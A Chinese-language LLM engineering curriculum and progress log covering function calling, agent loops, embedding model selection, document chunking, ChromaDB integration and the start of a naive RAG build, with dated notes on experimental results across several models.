- §4 的 refusal 换成"无法提取时怎么表达"：schema 里设计 `status` / 可空字段，而不是依赖厂商的 refusal 字段（百炼是否返回 refusal 未核实）
- 校验重试的通用函数放进 `framework/structured.py`，第 4 周工具参数校验会复用

**实际完成情况（2026-12-09）：** 5 个任务文件（01a / 02a / 03a / 04a / 05a），结果见 `src/week03_structured_output/docs/notes.md`。
- 01a：`review_models.py`；用 Pydantic 重判 04c 的 213 条可解析输出，和手写检查 212 条一致，多抓到一条重复关键词
- 02a：手写 schema vs Pydantic 生成；`framework/structured.py` 的 `to_strict_json_schema`
- 03a：JSON Mode 在生效的模型上把可解析率拉到 100%，但字段名照样乱；tongyi-xiaomi 完全忽略
- 04a：`extract()`；deepseek 执行结构但不执行长度约束；本地 1.5B 模型用 json_schema + 极简 prompt 比用长规则 prompt 准确率高 4 条；无关文本没有 status 字段时会编出一个"天气"商品
- 05a：`extract_with_retry()`；deepseek 反馈重试把 3/18 救到 18/18，原样重发 0 条；1.5B 模型读不懂反馈、原样复制上一次输出

#### 本周验收标准

- [x]  能熟练使用 Pydantic 定义复杂数据模型
- [x]  能手写 JSON Schema 并理解其与 Pydantic 的对应关系
- [x]  掌握 JSON Mode 和 Structured Outputs 的区别与使用场景
- [x]  实现了带重试机制的结构化输出提取函数
- [x]  建立了"校验 → 重试 → 降级"的完整防御链

---

### 第 4 周：函数调用（Function Calling）纯手写

> **本周内容：**
> 1. [Function Calling 的通信流程](#1-function-calling-的通信流程)  
> 2. [工具描述的 JSON Schema 编写](#2-工具描述的-json-schema-编写)  
> 3. [手写工具调度器（Tool Dispatcher）](#3-手写工具调度器tool-dispatcher)  
> 4. [多轮工具调用与对话循环](#4-多轮工具调用与对话循环)  
> 5. [从 Function Calling 到 Agent 的认知跃迁](#5-从-function-calling-到-agent-的认知跃迁)  



**课时：5天 | 技术点：30项 | 学习方式：动手实操**

#### 学习目标

- 01_理解 Function Calling 的完整通信流程（模型不执行函数，只告诉你该调哪个）
- 02_能用 JSON Schema 向模型描述本地函数的签名
- 03_能手写代码解析模型返回的 tool_calls，执行对应函数，并回传结果
- 04_掌握多工具并行调用的处理
- 05_理解这是所有 Agent 和 MCP 的最底层基石

#### 主讲内容

##### 1. Function Calling 的通信流程

**要做什么：** 彻底理解 Function Calling 不是"大模型执行了你的函数"，而是一个三步握手协议：

1. 你告诉模型有哪些函数可用（tools 参数）
2. 模型决定要调用哪个函数、传什么参数（返回 tool_calls）
3. 你执行函数，把结果以 tool 角色发回给模型

**要达到的效果：** 能画出 Function Calling 的完整时序图，理解每一步的数据流。

**技术点：**

- 01_tools 参数的结构：type="function"、function.name、function.description、function.parameters
- 02_模型响应中的 tool_calls 字段：id、function.name、function.arguments
- 03_tool 角色消息的构造：tool_call_id、content（函数执行结果）
- 04_完整的消息流：user → assistant(tool_calls) → tool(result) → assistant(final answer)
- 05_tool_choice 参数：auto（模型自己决定）、required（强制调用）、none（禁止调用）

**练习任务：**

```
任务1：画出 Function Calling 的完整时序图（手画或用 Mermaid）
任务2：构造一个 tools 数组，描述 get_weather(city: str) 函数
任务3：发送请求，打印模型返回的原始 JSON，找到 tool_calls 字段
任务4：手动构造 tool 角色的消息，把"晴天 25度"作为结果发回，观察模型的最终回答
```

##### 2. 工具描述的 JSON Schema 编写

**要做什么：** 学习如何用 JSON Schema 精确描述函数的参数，让模型知道该传什么。

**要达到的效果：** description 写得越好，模型调用的准确率越高。

**技术点：**

- 06_function.parameters 的 JSON Schema 结构
- 07_参数的 type、description、enum 约束
- 08_required 字段：哪些参数是必填的
- 09_复杂参数：对象类型、数组类型的参数描述
- 10_description 的撰写技巧：告诉模型"什么时候该调用这个函数"

**练习任务：**

```
任务1：描述一个 search_database(query: str, limit: int, category: enum) 函数
任务2：描述一个 send_email(to: str, subject: str, body: str, cc: list[str]) 函数
任务3：对比 description 写得好 vs 写得差时，模型调用的准确率
任务4：用 Pydantic 模型自动生成函数参数的 JSON Schema（结合第3周知识）
```

##### 3. 手写工具调度器（Tool Dispatcher）

**要做什么：** 写一个调度器，根据模型返回的 tool_calls，自动找到对应的 Python 函数并执行。

**要达到的效果：** 这就是所有 Agent 框架的核心——你在手写一个微型 Agent 运行时。

**技术点：**

- 11_工具注册表：用 dict 映射 function_name → callable
- 12_参数解析：json.loads(tool_call.function.arguments)
- 13_函数执行与结果序列化
- 14_错误处理：函数执行报错时，把错误信息作为 tool 结果返回给模型
- 15_异步执行：多个 tool_calls 的并行处理

**练习任务：**

```
任务1：实现一个 tool_registry = {"get_weather": get_weather, "calculate": calculate} 注册表
任务2：写一个 dispatch(tool_calls) 函数，自动解析并执行所有工具调用
任务3：模拟函数执行报错（如查询不存在的城市），观察把错误返回给模型后它如何应对
任务4：实现并行调用：模型同时请求查天气和查股价，两个函数并行执行
```

##### 4. 多轮工具调用与对话循环

**要做什么：** 实现完整的 Agent 循环：模型可能需要调用多次工具才能回答一个问题。

**要达到的效果：** 写出一个 while 循环，让模型持续思考和调用工具，直到它给出最终答案。

**技术点：**

- 16_循环判断：如果响应包含 tool_calls，继续循环；否则输出 content 并退出
- 17_多步推理：模型先查天气，再根据天气推荐穿搭
- 18_最大循环次数限制（防止死循环）
- 19_对话历史的完整维护（包含所有 tool 消息）
- 20_Token 消耗的累计计算

**练习任务：**

```
任务1：实现完整的 Agent 循环（while True → 调用模型 → 检查 tool_calls → 执行 → 回传 → 重复）
任务2：测试多步场景："帮我查北京天气，如果下雨就提醒我带伞"（需要先查天气再判断）
任务3：设置 max_iterations=5，超过后强制退出并告知用户
任务4：在每次循环中打印当前步骤、调用的工具、累计 Token 数
```

##### 5. 从 Function Calling 到 Agent 的认知跃迁

**要做什么：** 回顾本周所写的代码，认识到你已经手写了一个最简 Agent。理解框架（LangChain、LangGraph）本质上就是在封装这些逻辑。

**要达到的效果：** 建立"Agent = LLM + 工具 + 循环"的核心认知。后续学框架时不再迷茫。

**技术点：**

- 21_Agent 的本质：ReAct 循环（Reasoning + Acting）
- 22_你手写的代码 vs LangChain Agent 的对应关系
- 23_工具描述的质量决定 Agent 的智能程度
- 24_当前方案的局限：没有状态管理、没有错误恢复、没有可观测性
- 25_预告：这些局限就是后续引入 LangGraph 和 Harness 的动机

**练习任务：**

```
任务1：给你的 Agent 加入 5 个工具（查天气、计算器、查时间、翻译、搜索模拟），测试它的多工具选择能力
任务2：记录 Agent 在 10 个不同问题上的表现，找出它"选错工具"的案例
任务3：尝试优化工具的 description，看能否提高选择准确率
任务4：写一份总结文档：Function Calling 的完整流程图 + 你遇到的坑 + 解决方案
```

#### 开课复审（2026-12-09）

开课前用同一组请求探测了 7 个免费模型和本地 qwen2.5:1.5b、qwen3:4b（`tools`、流式、并行、`tool_choice`、`parallel_tool_calls`、`strict`、thinking + 工具），结果改变了几处练习重点：

- **流式 tool_calls 是分片的**：云端模型先发一个带 `id`/`name`、`arguments` 为空的分片，后面按 `index` 追加 `arguments` 片段；Ollama 一次给全。拼接要按 `index` 累加，不能按 `id`（后续分片不带 id）。`stream_chat` 先补这个能力
- **`tool_choice` 不是每个模型都执行**：qwen4 / deepseek 执行 `required` 和指定函数；kimi 执行但同时输出一大段正文；两个 tongyi-xiaomi 模型对 `required`/指定函数返回 `finish_reason="tool_calls"` 但 `tool_calls` 是空列表，对 `none` 反而照样调用；Ollama 三种都不执行。所以"强制调用"不能只靠 API 参数，代码要检查
- **强制调用会逼模型编参数**：问"介绍一下你自己"却 `required` 天气工具，模型编出 `city="北京"`；指定股票工具时 deepseek 一次编了 3 个股票代码。这是 tool_choice 一节要演示的坑
- **百炼不校验工具协议**：漏掉 tool 消息、`tool_call_id` 填错，请求都照常返回（OpenAI 官方接口会报 400，未在本项目实测）。协议正确性要自己保证，所以 dispatcher 要配一个消息检查函数
- **`parallel_tool_calls=False`**：qwen4 / deepseek 执行，kimi 不执行
- **thinking + 工具**：4 个模型第二轮带不带 `reasoning_content` 都能正常回答，本项目先不回传

结合外部材料《Agent 工具调用失败处理指南》（只当线索），§3 的错误处理按失败类型分开处理，而不是一律重试：
- 参数错误 → 把校验错误返回给模型让它改（复用第 3 周 `framework/structured.py` 的反馈思路）
- 业务失败（城市不存在、权限不足）→ 作为工具结果告诉模型，不重试
- 临时故障（超时、限流）→ 只对**没有副作用**的工具做有限次退避重试
- 有副作用的工具（发邮件、下单）→ 不自动重试；了解 idempotency key（幂等键：同一次业务操作带同一个编号，下游收到重复请求时返回上次结果）的概念。补偿、熔断、断点恢复留到第 15 周

tool prompting（从第 2 周分流过来）放在 §2 和 §5：除了"选对工具"，还要统计**不该调用时调用了**（over-calling）和**该调用却没调用**两类错误；测试集里放无需工具的问题和两个工具都像的歧义问题。

工具返回的内容同样不可信（可能被注入指令，即 indirect prompt injection 间接提示注入），本周只在 notes 里记一个例子，防护留到第 12/15 周。

**实际完成情况（2026-12-09）：** 5 个任务文件（01a / 02a / 03a / 04a / 05a），结果见 `src/week04_function_calling/docs/notes.md`。
- 01a：Part A 手动握手；Part B tool_choice × 8 个模型（tongyi-xiaomi 和本地 1.5B 不执行 tool_choice，强制调用时 5 个模型都编了参数）；Part C 百炼对 3 种协议错误都不报错，`check_tool_protocol` 都能查出
- 02a：§2 的练习改成 4 个容易混淆的办公工具（`office_tools.py`）+ 24 题（5 类）× 4 版描述 × 4 个模型。强模型上 bare 版的失败几乎全在参数（无 enum 时填中文状态），边界句子在这份题上测不出作用；schema 写了 maximum 50 仍有模型填 100；本地 1.5B 主要是嘴上说查、实际不调
- 03a：`ToolRegistry`（注册、生成 schema、校验、按失败类型处理、副作用工具不重试 + 幂等键、线程池并行、结果截断）+ 19 项离线测试；6 个错误场景 × 6 个模型 × 3 次：写清楚的错误信息多数模型都能正确处理，1.5B 不会自己改参数；模型会在 dispatcher 重试后再重试；知识库超时时部分模型用"常识"补答；一条直白的注入 6 个模型都没上当
- 04a：`framework/agent.py` 的 `run_agent`（max_iterations、finalize、每轮协议检查、on_step）+ 交互式 CLI；5 个多步任务 × 6 个模型 × 2 次：强模型都能完成依赖链并把独立查询并行发出，多步任务 token 约为单步的 1.5-2 倍；1.5B 会把有依赖的调用并行发出，发出了带占位符的邮件；永远"处理中"的工具让 4 个模型轮询到上限，finalize 的总结都如实
- 05a：5 个通用工具（`general_tools.py`）× 24 题（dev / holdout 各 12）× 2 版描述 × 5 个模型，用 `run_agent` 跑完整任务。D1 一句话描述下强模型 over-call（普通翻译也调术语工具）但答案都对，tongyi-xiaomi 不调术语工具、自己编公司译名；只看 dev 失败写的 D2 在 holdout 上提升和 dev 一样大；1.5B 会把调用写成正文 JSON。总结见 notes §6

#### 本周验收标准

- [x]  能完整画出 Function Calling 的时序图并解释每一步
- [x]  实现了工具注册表 + 调度器 + Agent 循环的完整代码
- [x]  Agent 能处理多步推理场景（需要多次工具调用）
- [x]  实现了错误处理和最大循环次数限制
- [x]  产出一份 Function Calling 学习总结文档

---

## 阶段二：手搓 RAG 与 Embedding 选型（第 5-8 周）

> 目标：理解 RAG 不是魔法，只是"先搜索再回答"。全手动实现，不用 LangChain。

---

### 第 5 周：Embedding 与向量检索基础

> **本周内容：**
> 1. [Embedding 的本质与 API 调用](#1-embedding-的本质与-api-调用)  
> 2. [余弦相似度（半天搞定）](#2-余弦相似度半天搞定)  
> 3. [Embedding 模型选型实验](#3-embedding-模型选型实验)  
> 4. [纯内存语义搜索 Demo](#4-纯内存语义搜索-demo)  
> 5. [Embedding 的局限性认知](#5-embedding-的局限性认知)  



**课时：5天 | 技术点：25项 | 学习方式：动手实操**

#### 学习目标

- 01_理解 Embedding（向量嵌入）的本质：把文本变成数字数组，语义相近的文本数组也相近
- 02_掌握 Embedding API 的调用（云端 + 本地）
- 03_理解余弦相似度的计算原理（半天即可，不深入数学）
- 04_掌握 Embedding 模型的选型：不同模型在中英文、长短文本上的表现差异
- 05_能实现一个纯内存的语义搜索 Demo

#### 主讲内容

##### 1. Embedding 的本质与 API 调用

**要做什么：** 调用 Embedding API，把一段文本变成一个浮点数数组（向量）。理解"语义相近的文本，向量也相近"这个核心概念。

**要达到的效果：** 能把任意文本转为向量，并直观感受到语义相似的文本向量确实"靠近"。

**技术点：**

- 01_Embedding 的概念：文本 → 高维空间中的一个点
- 02_调用 OpenAI/DeepSeek 的 Embedding API
- 03_调用本地 Ollama 的 Embedding 模型（如 nomic-embed-text）
- 04_向量的维度：384维、768维、1536维、3072维的含义
- 05_Embedding 的输入限制：最大 Token 数

**练习任务：**

```
任务1：把 "我喜欢吃苹果" 和 "我爱吃水果" 分别转为向量，打印前 10 个维度的值
任务2：把 "我喜欢吃苹果" 和 "苹果公司股价上涨" 转为向量，准备后续对比
任务3：用 Ollama 本地 Embedding 模型做同样的事，对比速度和维度
任务4：测试超长文本（超过模型限制）时 API 的报错行为
```

##### 2. 余弦相似度（半天搞定）

**要做什么：** 用 Numpy 实现余弦相似度计算，理解"两个向量越相似，余弦值越接近 1"。

**要达到的效果：** 能计算任意两个向量的相似度分数，验证语义相似的文本确实得分高。

**技术点：**

- 06_余弦相似度公式：cos(A,B) = (A·B) / (|A| × |B|)
- 07_用 Numpy 实现：np.dot(a, b) / (np.linalg.norm(a) * np.linalg.norm(b))
- 08_相似度分数的含义：1=完全相同，0=无关，-1=完全相反
- 09_欧氏距离 vs 余弦相似度的区别与适用场景
- 10_归一化向量的简化计算

**练习任务：**

```
任务1：计算 "我喜欢吃苹果" vs "我爱吃水果" 的相似度（应该很高）
任务2：计算 "我喜欢吃苹果" vs "苹果公司股价上涨" 的相似度（应该较低）
任务3：计算 "我喜欢吃苹果" vs "量子力学的基本原理" 的相似度（应该很低）
任务4：把结果排序，验证语义越相近分数越高
```

##### 3. Embedding 模型选型实验

**要做什么：** 对比不同 Embedding 模型在中文、英文、长文本、短文本上的表现差异。这比数学重要 100 倍。

**要达到的效果：** 面对实际项目，能快速选择最适合的 Embedding 模型。

**技术点：**

- 11_主流 Embedding 模型：text-embedding-3-small/large、BGE-M3、Jina-embeddings-v3
- 12_中文 Embedding 的特殊性：BGE 系列在中文上的优势
- 13_维度与性能的权衡：维度越高越准但越慢越贵
- 14_MTEB 排行榜：如何查看模型的公开评测分数
- 15_多语言 Embedding vs 单语言 Embedding

**练习任务：**

```
任务1：准备 10 组中文语义相似/不相似的句子对
任务2：分别用 text-embedding-3-small 和 BGE（本地 Ollama）计算相似度，对比哪个更准
任务3：测试长文本（500字以上）的 Embedding 质量
任务4：制作一份"Embedding 模型选型对比表"（模型名、维度、中文表现、速度、价格）
```

##### 4. 纯内存语义搜索 Demo

**要做什么：** 不用任何数据库，用 Python list 存储向量，实现一个最简单的语义搜索。

**要达到的效果：** 输入一个问题，从 20 条预存文本中找出最相关的 3 条。

**技术点：**

- 16_文档集合的向量化：批量调用 Embedding API
- 17_暴力搜索（Brute Force）：遍历所有向量计算相似度
- 18_Top-K 检索：返回相似度最高的 K 条结果
- 19_相似度阈值：低于某个分数的结果不返回
- 20_搜索结果的格式化输出（分数 + 原文）

**练习任务：**

```
任务1：准备 20 条关于 Python 编程的 FAQ（问题+答案）
任务2：把所有问题转为向量存入 Python list
任务3：实现 search(query, top_k=3) 函数，返回最相关的 3 条
任务4：测试各种问法（同义词、口语化表达），观察搜索质量
```

##### 5. Embedding 的局限性认知

**要做什么：** 通过实验发现 Embedding 搜索的局限，为后续引入混合检索做铺垫。

**技术点：**

- 21_关键词精确匹配的失败案例（如搜索特定错误码）
- 22_长文本 vs 短文本的 Embedding 质量差异
- 23_领域专业术语的 Embedding 表现
- 24_Embedding 不理解否定（"不喜欢" vs "喜欢" 可能很相似）
- 25_预告：这些问题将在第 10 周通过混合检索解决

**练习任务：**

```
任务1：搜索一个特定的错误码（如 "ERR_CONNECTION_REFUSED"），观察语义搜索是否能找到
任务2：搜索 "不喜欢 Python" 和 "喜欢 Python"，对比它们与同一文档的相似度
任务3：记录 5 个语义搜索失败的案例，分析原因
任务4：思考：什么情况下应该用关键词搜索而非语义搜索？
```

#### 团队任务对齐与 2026 复审（D3，开课时再细化）

团队 Month 1 要求 RAG 链路，本周按"一个人从头到尾"走。复审后对上面内容的调整：

- **选型方法改为检索指标**：只比句子对的余弦值太弱。在自己的语料上造 20-30 条 (问题, 应命中的文档) 对，比 hit@k(前 k 条结果里是否包含正确文档的比例) 和 MRR(Mean Reciprocal Rank 平均倒数排名：正确文档排第几，取倒数再平均)，同时记录维度、延迟、成本。问题集和用来调试的样例要分开（避免 evaluation leakage 数据泄漏）。
- **不同模型的余弦分数不能直接比大小**：每个模型的分数分布不同，只比排序和检索指标，不比绝对分数。
- **query 与 document 可能需要不同的指令前缀**（部分 embedding 模型要求检索时给"查询"和"文档"加不同提示，不加会掉点）。具体写法看所选模型的官方文档，不要凭印象。
- **部分模型支持降低向量维度**（省存储，略损精度），是否支持、怎么用要查文档。
- **query 和 document 必须用同一个模型编码**（落在同一个向量空间）：换模型要重建索引。可做一个小实验验证——用 A 模型编码文档、B 模型编码查询，看检索结果会多离谱（维度不同会直接报错，维度相同也应该得到没意义的分数；这是待验证的预期，以实测为准）。
- **本地模型要先 `ollama pull`**：本机目前没有任何 embedding 模型。候选名字（如 BGE-M3、nomic-embed-text、Qwen3-Embedding）来自教练的知识，实际是否可用、大小是否可接受要自己确认。
- **数据安全**：练习语料只用公开或自造的样例；HR 真实文档是否可发外部 API 是项目上线前要确认的合规问题。
- 做完后在 notes 里写一份选型结论，供团队分享使用。

**实际完成情况（2026-12-07）：** 拆成 4 个任务文件 05a-05d，结果见 `src/week05_embedding/docs/notes.md`。
- 05a 基础调用：云端 + 两个本地模型（nomic-embed-text-v2-moe、embeddinggemma-2:270m）；发现云端每条输入固定多计 16 token、向量已归一化、本地超长输入静默截断
- 05b 余弦相似度 + 纯内存搜索（原 §2、§4 合并）
- 05c 选型：48 篇自造语料（含 24 篇干扰文档）、dev/test 分开，比 hit@k / MRR；另测了指令前缀、标题、维度、混用模型
- 05d 局限性：否定词、长文本稀释与截断稳定复现；**错误码和内部代号的失败在小语料上没有复现**，留到第 10 周用大语料验证

#### 本周验收标准

- [ ]  能调用云端和本地 Embedding API 将文本转为向量
- [ ]  理解余弦相似度并能手写计算
- [ ]  完成 Embedding 模型选型对比实验（含 hit@k / MRR）
- [ ]  实现了纯内存的语义搜索 Demo
- [ ]  记录了 Embedding 搜索的局限性案例

---

### 第 6 周：文档解析与分块策略

> **本周内容：**
> 1. [文档格式解析](#1-文档格式解析)  
> 2. [分块策略详解](#2-分块策略详解)  
> 3. [Overlap（重叠）策略](#3-overlap重叠策略)  
> 4. [元数据保留](#4-元数据保留)  
> 5. [分块质量评估](#5-分块质量评估)  



**课时：5天 | 技术点：25项 | 学习方式：动手实操**

#### 学习目标

- 01_掌握 PDF、Markdown、HTML、Word 等常见文档格式的文本提取
- 02_理解为什么要分块（Chunking）：大模型有上下文限制，长文档必须切片
- 03_掌握多种分块策略及其适用场景
- 04_理解 Overlap（重叠）的作用：防止关键信息被切断
- 05_能根据文档类型选择最优的分块方案

#### 主讲内容

##### 1. 文档格式解析

**要做什么：** 学习从各种格式的文件中提取纯文本。

**技术点：**

- 01_PDF 解析：PyPDF2（简单）、pdfplumber（表格友好）、PyMuPDF（速度快）
- 02_Markdown 解析：保留结构信息（标题层级）
- 03_HTML 解析：BeautifulSoup 提取正文，去除导航/广告
- 04_Word (.docx) 解析：python-docx 库
- 05_OCR 场景：扫描件 PDF 需要 OCR（了解即可，如 Tesseract）

**练习任务：**

```
任务1：用 PyMuPDF 解析一个 PDF，提取全部文本并保留页码信息
任务2：解析一个 Markdown 文件，按标题层级拆分为段落
任务3：解析一个网页 HTML，只提取正文内容
任务4：对比不同 PDF 库在同一文件上的提取质量
```

##### 2. 分块策略详解

**要做什么：** 学习将长文档切成适合 Embedding 和检索的小块。

**技术点：**

- 06_为什么要分块：Embedding 模型有输入限制（通常 512-8192 Token）
- 07_固定大小分块：按字符数/Token 数切割
- 08_按分隔符分块：按段落（\n\n）、按句子（。！？）切割
- 09_递归分块：先按大分隔符切，太长再按小分隔符切
- 10_语义分块：用 Embedding 检测语义断点（进阶）

**练习任务：**

```
任务1：实现固定大小分块（chunk_size=500字符），观察切割效果
任务2：实现按段落分块，观察段落长短不一的问题
任务3：实现递归分块：先按 \n\n 切，超过 500 字的再按 。切
任务4：对比三种策略在同一文档上的分块数量和质量
```

##### 3. Overlap（重叠）策略

**要做什么：** 理解为什么相邻块之间需要重叠一部分内容。

**技术点：**

- 11_Overlap 的作用：防止一句话被切成两半，导致两个块都不完整
- 12_Overlap 大小的选择：通常为 chunk_size 的 10%-20%
- 13_Overlap 过大的问题：冗余增加、存储浪费、检索时重复
- 14_Overlap 过小的问题：信息断裂、检索质量下降
- 15_实现带 Overlap 的分块函数

**练习任务：**

```
任务1：实现 chunk_text(text, chunk_size=500, overlap=100) 函数
任务2：用 overlap=0 和 overlap=100 分别分块，找出信息被切断的案例
任务3：验证 overlap 确实解决了信息切断问题
任务4：实验不同 overlap 比例（10%、20%、30%），找到最佳平衡点
```

##### 4. 元数据保留

**要做什么：** 分块时保留每个块的来源信息（文件名、页码、章节标题），检索时能告诉用户"答案来自哪里"。

**技术点：**

- 16_每个 chunk 附带 metadata：source_file、page_number、section_title
- 17_按文档结构分块：利用标题层级作为分块边界
- 18_chunk_id 的生成策略
- 19_metadata 在后续检索中的过滤作用
- 20_数据结构设计：{"text": "...", "metadata": {...}, "embedding": [...]}

**练习任务：**

```
任务1：修改分块函数，为每个 chunk 添加 metadata（来源文件、块序号）
任务2：解析一个有标题结构的文档，按标题分块并记录章节信息
任务3：设计 Chunk 的 Pydantic 模型（结合第3周知识）
任务4：实现一个 document_processor(file_path) 函数，输入文件路径，输出 List[Chunk]
```

##### 5. 分块质量评估

**要做什么：** 如何判断分块效果好不好？建立评估意识。

**技术点：**

- 21_好的分块标准：语义完整、长度适中、信息不丢失
- 22_人工抽检：随机抽 10 个块，看是否能独立理解
- 23_检索测试：用已知问题搜索，看能否命中正确的块
- 24_块大小的影响：太小信息不全，太大噪音太多
- 25_不同文档类型的最佳分块策略总结

**练习任务：**

```
任务1：准备 5 个测试问题，验证分块后能否通过语义搜索找到正确答案
任务2：对比 chunk_size=200 vs 500 vs 1000 的检索效果
任务3：总结一份"分块策略速查表"：什么文档用什么策略
任务4：处理一个真实的技术文档（如 Python 官方文档的某一章），完成完整的解析+分块流程
```

#### 北极星对齐（D2 补充，开课时再细化）

本周为产品补上**代码内容检索**的基础，解决"代码在哪里、做什么"：

- 代码文件按 AST（Abstract Syntax Tree，抽象语法树）、函数、类切分；按字符或段落切分会把一个函数切断
- 每个代码 chunk 的 metadata：文件路径、符号名（函数名/类名）、行号范围、语言
- 起步用 Python 自带的 `ast` 模块；多语言场景了解 tree-sitter 即可

**追加验收：**

- [x]  对一个小型 Python 仓库实现函数/类级切分，每个 chunk 带文件路径、符号名、行号（06d，对象是本仓库的 `src/framework`）

#### 团队任务对齐与外部线索（D3，开课时再细化）

团队要求解析 PDF / Word / Excel。大纲原有 PDF、Markdown、HTML、Word，**补 Excel**（读取库自行选型确认；注意按"表 / 行 / 区域"理解结构，不要只拍平成一段文本）。

下面几条来自个人收藏的外部视频/文章摘要，**来源未核实、其中的数字都没有实验依据**，只当"待验证的假设"，动手实测后再下结论：

- PDF 存的是排版指令，不是结构化内容。先判断是**文本型还是扫描件**（看能提取出多少字符，接近 0 就是扫描件，需要 OCR）。
- 版面还原：页眉、页脚、页码要清洗（否则向量库会混进"第3页共20页"这类噪声）；多栏要按阅读顺序拼接；表格要整块保留，别从中间切断。
- 每个 chunk 带出处元数据（文件、页码、章节标题），为第 8 周的来源引用做准备。
- **父子分块**（parent-child chunking：用小块做索引，命中后返回它所属的大块）：可以和固定大小分块做 hit@k 对比实验，看是否真有提升。
- 验证方式：找一份带表格和页眉页脚的 PDF，对比"直接提取"和"清洗后"的 chunk，统计噪声 chunk 的数量。

**追加验收：**

- [x]  补上 Excel 解析
- [x]  对一份含表格、页眉页脚的 PDF，对比清洗前后的 chunk 质量

**实际完成情况（2026-12-07）：** 4 个任务文件，结果见 `src/week06_chunking/docs/notes.md`。
- 样例语料：`data/build_sample_docs.py` 生成虚构公司的 6 份文档（PDF 含页眉页脚和表格、扫描件、Word、Excel、HTML、Markdown），故意埋了 2 处文档冲突和 1 个多跳问题，第 7、8 周共用；24 个带 evidence 标注的问题
- 06a 解析：代码在 `framework/parsing.py`；扫描件用视觉模型 OCR（`framework/vision.py`，qwen3-vl-plus），发现 OCR 会认错字（"内"→"內"）
- 06b 切分：`framework/chunking.py`（固定 / 段落 / 递归、overlap、表格整块、contextual header、父子分块）；Chunk 用 dataclass 而不是 Pydantic（第 3 周还没学）
- 06c 评估：13 种配置比 hit@k / MRR。结论：切在哪里（递归 vs 固定）比切多大影响大得多；不清洗 PDF、不做 OCR 都有明确的失败案例；contextual header 在这份语料上没有可测出的提升
- 06d 北极星：AST 按函数切分，固定 400 字符会切断 29/37 个函数

#### 本周验收标准

- [ ]  能解析 PDF、Markdown、HTML 三种格式的文档
- [ ]  实现了至少 3 种分块策略并能对比优劣
- [ ]  理解 Overlap 的作用并实现了带重叠的分块
- [ ]  每个 chunk 都带有完整的 metadata
- [ ]  产出分块策略速查表

---

### 第 7 周：向量数据库集成

> **本周内容：**
> 1. [向量数据库选型](#1-向量数据库选型)  
> 2. [ChromaDB 实战](#2-chromadb-实战)  
> 3. [检索质量优化](#3-检索质量优化)  



**课时：5天 | 技术点：20项 | 学习方式：动手实操**

#### 学习目标

- 01_理解为什么需要向量数据库（内存存储不持久、不可扩展）
- 02_掌握 ChromaDB 的安装、存储、检索全流程
- 03_理解向量索引的基本原理（ANN 近似最近邻）
- 04_掌握 metadata 过滤检索
- 05_能将第 6 周的分块结果存入向量数据库并检索

#### 主讲内容

##### 1. 向量数据库选型

**技术点：**

- 01_为什么不能用 Python list 存向量：数据量大时暴力搜索太慢、不持久化
- 02_主流向量数据库对比：ChromaDB（轻量本地）、Milvus（生产级）、Qdrant（Rust 高性能）、Pinecone（云托管）
- 03_选型建议：学习阶段用 ChromaDB，生产环境用 Milvus/Qdrant
- 04_ANN（近似最近邻）索引原理：HNSW、IVF 的基本概念
- 05_向量数据库 vs 传统数据库的区别

##### 2. ChromaDB 实战

**技术点：**

- 06_ChromaDB 安装与初始化
- 07_Collection 的创建与管理
- 08_文档的添加：documents + embeddings + metadatas + ids
- 09_查询：query_texts / query_embeddings + n_results
- 10_metadata 过滤：where 条件（如只搜某个文件的内容）

**练习任务：**

```
任务1：安装 ChromaDB，创建一个 collection
任务2：把第 6 周处理好的 chunks 全部存入 ChromaDB
任务3：实现语义搜索：输入问题，返回最相关的 5 个 chunk
任务4：实现 metadata 过滤：只搜索某个特定文件的内容
任务5：测试持久化：关闭程序后重新打开，验证数据还在
```

##### 3. 检索质量优化

**技术点：**

- 11_n_results 的选择：返回太多噪音大，太少可能漏掉答案
- 12_相似度分数阈值过滤
- 13_去重：相邻的重叠块可能都被召回，需要去重
- 14_多 collection 管理：不同类型的文档存不同 collection
- 15_索引重建：文档更新后如何增量更新向量库

**练习任务：**

```
任务1：对比 n_results=3 vs 5 vs 10 的检索质量
任务2：实现相似度阈值过滤（分数低于 0.7 的不返回）
任务3：实现增量更新：新增一个文档时，只处理新文档的 chunks
任务4：设计一个 VectorStore 类，封装所有向量数据库操作
```

#### 本周验收标准

- [x]  ChromaDB 环境搭建完成，能正常存取数据
- [x]  第 6 周的所有 chunks 已存入向量数据库
- [x]  实现了带 metadata 过滤的语义搜索
- [x]  封装了 VectorStore 类，接口清晰
- [x]  理解 ANN 索引的基本原理

**实际完成情况（2026-12-07）：** 合并成一个任务文件 07a，结果见 `src/week07_vector_db/docs/notes.md`。
- `framework/vector_store.py`：VectorStore 接口（便于以后换 MongoDB）+ ChromaVectorStore（cosine、模型和维度写进 collection metadata 并在打开时校验、按文件哈希增量同步、3-gram 去重）
- 发现：不加过滤时 2024 版旧文档排在 2025 版前面，用 metadata 里的年份过滤可解决；阈值无法完美区分可回答和无关问题（"股票期权"0.406 混在真问题中间）
- MongoDB Vector Search 只记了要点，未实测

---

### 第 8 周：组装 Naive RAG 并直面缺陷

> **本周内容：**
> 1. [RAG 完整流程组装](#1-rag-完整流程组装)  
> 2. [Naive RAG 的典型缺陷](#2-naive-rag-的典型缺陷)  
> 3. [简单优化尝试](#3-简单优化尝试)  



**课时：5天 | 技术点：25项 | 学习方式：动手实操**

#### 学习目标

- 01_将前几周的所有组件串联，搭建完整的 RAG 系统
- 02_理解 RAG 的完整流程：Query → Retrieve → Augment → Generate
- 03_体验 Naive RAG 的实际效果和明显缺陷
- 04_记录所有失败案例，为后续优化做准备
- 05_建立"RAG 不是银弹"的认知

#### 主讲内容

##### 1. RAG 完整流程组装

**要做什么：** 把文档解析、分块、Embedding、向量存储、检索、Prompt 拼接、大模型生成全部串起来。

**技术点：**

- 01_完整流程：用户提问 → 问题转向量 → 查向量库 → 召回 Top-K 块 → 拼接到 Prompt → 大模型回答
- 02_RAG Prompt 模板设计："根据以下参考资料回答问题，如果资料中没有答案请说不知道"
- 03_上下文拼接策略：多个 chunk 如何组织（编号、分隔符）
- 04_来源引用：在回答中标注"答案来自第X页"
- 05_完整的 rag_query(question) 函数实现

**练习任务：**

```
任务1：实现完整的 rag_query(question) 函数
任务2：准备 10 个测试问题，记录 RAG 的回答质量（1-5分打分）
任务3：实现来源引用：回答末尾附上参考来源
任务4：对比有 RAG vs 无 RAG（直接问大模型）的回答质量
```

##### 2. Naive RAG 的典型缺陷

**要做什么：** 通过大量测试，发现 Naive RAG 的各种问题。

**技术点：**

- 06_检索失败：用户问法与文档表述不一致，搜不到正确内容
- 07_噪音干扰：召回的内容不相关，误导大模型
